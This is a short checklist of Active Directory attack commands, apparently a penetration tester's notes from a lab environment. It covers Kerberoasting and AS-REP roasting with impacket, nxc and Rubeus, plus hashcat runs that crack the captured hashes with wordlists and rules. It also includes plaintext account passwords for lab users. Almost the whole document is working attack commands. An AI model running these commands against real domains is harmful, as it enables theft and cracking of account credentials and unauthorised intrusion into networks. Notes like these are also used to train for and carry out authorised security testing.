
- From Kali
	- Fake Time
		- [ ] `ntpdate -q 192.168.207.70`
		- [ ] `faketime "2026-08-26 09:35:01" impacket-GetUserSPNs -request -dc-ip 192.168.207.70 corp.com/jeff:HenchmanPutridBonbon11 -outputfile hashes.kerberoast`
	- [ ] `impacket-GetNPUsers <domain>/ -usersfile users.txt`
	- [ ] `impacket-GetNPUsers -dc-ip <DC-IP> -usersfile users.txt -format hashcat -outputfile hashes.asreproast corp.com -no-pass`
	- [ ] `impacket-GetNPUsers -dc-ip 192.168.207.70 -request -outputfile hashes_group2.asreproast corp.com/pet:'pasword'`
	- [ ] `nxc ldap 172.16.138.6 -d relia.com -u 'jim' -p 'Castello1!' -asreproast asrep.txt`
	    
	- [ ] `sudo hashcat -m 18200 hashes_group2.asreproast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force`
	- [ ] `sudo hashcat -m 18200 hashes_group2.asreproast --show`
	    
	
- Form Windows
	- [ ] `.\Rubeus.exe asreproast /nowrap`
	- [ ] `sudo hashcat -m 18200 hashes.asreproast2 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force`
